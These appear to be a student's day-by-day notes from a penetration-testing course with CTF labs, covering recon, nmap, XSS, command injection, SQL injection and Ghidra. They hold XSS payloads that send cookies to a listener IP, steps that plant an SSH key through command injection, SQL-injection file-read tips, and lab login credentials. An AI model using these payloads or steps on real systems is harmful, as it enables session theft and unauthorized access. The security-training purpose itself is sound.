# Day 1  
## morning  
### CTFs  
> Stack number 14  
> User: PAMU-007-M  
> Pass: Eta0RPadogUVAK1  
> PIVOT: 10.50.34.25  
### Pen Testing  
> Phase 1 = Mission Definition (Goals/Targets, Scope, RoE)  
> Phase 2 = Recon (Info Gathering)  
> Phase 3 = Footprinting (Scan/Interact with Target/Resources)  
> Phase 4 = Exploitation/Initial Access (Initial Foothold)  
> Phase 5 = Post-Exploitation (Persistence, escalation, obfuscation, exfiltration)  
> Phase 6 = Document (Report on the Mission)  
> Must take opnotes through entire process  
> Executive Summary vs Technical Summary  
### Exploitation Research  
> Initial Access (Phishing, Social Engineering, Sniffing)  
> Recon -> Attack  
> Leverage what you learned about the network  
> CVEs  
> Pair their vulnerabilities to known exploits  
> Open research and through your organization  
> MITRE ATTACK, exploit-db.com  
> Everything depends on the Mission Objectives  
> COMSEC (Communication Security)  
> NIPR, SIPR, JWICS  
> Test exploits, and verify effectiveness  
> Maximize efficiency and minimize footprint  
> Delegate and plan  
### Scanning and Recon  
> OSINT (Appropriate Documentation, Usage of Data, Methods)  
> Documentation  
> Collection and Use (Limits and Documentation)  
> Rules, Laws, Titles  
> Data to Collect (Web Data, Sensitive Data, Publicly Accessible, Social Media, Domain/IP Data)  
> HTML (web, tags, CSS)  
> Browsers are client-side interpretation, utilizes elements, redirects for server interaction  
> Host Discovery, Port Enumeration, Port Interrogation  
### Ping Sweep  
```
for i in {1..254} ;do (ping -c 1 IP.$i | grep "bytes from" &) ;done | awk -F" " '{print $4}' | sed s/://g
```
### Nmap  
```
nmap IP -Pn -p- #for every port  
nmap IP -Pn -sS/-sT  
nmap -iL #input list file.txt -Pn  
nmap -Pn IP--script SCRIPTNAME.nse -p PORT #scripts in /usr/share/nmap/scripts  
#http-enum, smb-os-discovery, banner  
```
## afternoon  
### CTFd's  
# Day 2  
## morning  
### Web Exploitation  
> Server/Client Relationship  
> Server provides service, client requests  
> Client is restricted to only what the server allows  
> HTTP (Get, Head, Post, Put)  
> Response Codes (10X inform, 2XX success, 30X redirect, 4XX client error, 5XX server error)  
> wget -r = recover/download ftp/web  
> curl = can use pipes, upload  
> JavaScript, allows webpage to be changed, allows interaction with client, runs clientside, .JS  
> CSS makes everything look nice  
> Robots.txt, instructions for web page, tells crawlers and bots what to do  
> nikto v -h <IP>  
### XSS  
> XSS = insertion of code into a webpage, executes in the victims browser  
> Misconfigured websites along with unsanitized Get, Post and Put methods allow this  
> Reflected = most common, transient, very passive  
> Occurs in error messages, search results, sent through intermediate media  
> BASE64 encoded usually  
> Stored = resides on a site, requires user to visit site  
> Remains on the site, persistent  
> Cookie Monster  
```
<script>document.location="http://10.50.27.45:PORT/?username=" + document.cookie;</script>
<script>window.location.href="http://website/?"+document.cookie;</script>
<script>write.location.href="http://10.50.27.45:PORT"</script>
```
> Capture cookies with document.cookie  
> Keystrokes with bind KEYDOWN, KEYUP  
> Sensitive Data with document.body.innerHTML  
> Server Side Injection  
> read/execute outside of web server's directory  
> use ../../ relative paths to manipulate server-side file path  
> Malicious File upload = server doesn't validate extension/size, code shells, upload and call file  
> Command Injection = application on server is vulnerable, allowing code execution  
> if user input is not validated, you can stack your commands onto/after a legitimate one  
### SSH Keys  
> create public key, upload, and drop it on the server  
```
; mkdir /var/www/ssh_  
; ls -l /var/www/  
ssh-keygen -t rsa 
cat ~/.ssh/id_rsa.pub  
#find who you are on the server, read /etc/passwd to find their home directory, check shell  
#check to see if they have a .ssh directory, if not, make it  
mkdir /usr/home/.ssh  
echo "Your public key output" >> /usr/home/.ssh/authorized_keys  
cat /usr/home/.ssh/authorized_keys  
```
## afternoon  
# Day 3  
## morning  
### SQL  
> https://sqlbolt.com  
> Structured Query Language- ANSI Standard  
> Commands  
```
SELECT | Extracts data from a database
UNION | Used to COMBINE the result-set of TWO OR MORE SELECT STATEMENTS
USE | Selects the DB to use
UPDATE | Updates data in a database
DELETE | Deletes data from a database
INSERT INTO | Inserts new data into a database
CREATE DATABASE | Creates a new database
ALTER DATABASE | Modifies a database
CREATE TABLE | Creates a new table
ALTER TABLE | Modifies a table
DROP TABLE | Deletes a table
CREATE INDEX | Creates an index (search key)
DROP INDEX | Deletes an index
```
### Injections  
> Use Valid SQL Queries to run  
> Input fields must be sanitized, and misconfigs can lead to vulnerabilities  
> Strings vs Integers  
> Information_Schema  
> Get vs Post  
> Unsanitized = To find input fields use ' (single quote)  
> Sanitized = input fields are checked, can't contain single quote  
> single quote closes a variable  
> truth statements, server opens/close with single quotes  
> semi-colon (;) to stack statements  
> You can place the truth statements within the url  
> UNION SELECT ...,... FROM ... WHERE... to nest statements  
> \# or -- tells Database to ignore everything after  
> load_file("/etc/passwd") #  
> write_file("")  
> table_schema, table_name, from information_schema.tables  
> @@version  
> database()  
> columns, table, database  
> column_name, table_name, database_name  
## afternoon  
# Day 4  
## morning  
### Reverse Engineering  
> x86_64 Assembly  
> %rax (first return register), %rbp (base pointer, keeps track of stack's base), %rsp (stack pointer, top of stack)  
> Heap = allocatable, Stack = passing arguments, General Register (store data, or memory address location), Control (changes or controls the behavior of a CPU), Flags (Current State of Processor)  
> Memory Offset = Instruction Pointer (holds memory address for next instruction)  
> Workflow = Static, Behavioral, Dynamic, Disassembly, Document Findings  
> Debug, Disassemble, Find the Problem, Adjust the Instructions, Apply, Save, Execute  
```
MOV rax, rbx #rbx value moves overwrites rax value  
#open ghidra, start a project, click the dragon, import file  
#search, search for strings, go to that place in memory, analyze, convert as needed  
#looks for things discovered during static analysis  
#look back through functions and variables  
#param1 = user input  
```
## afternoon  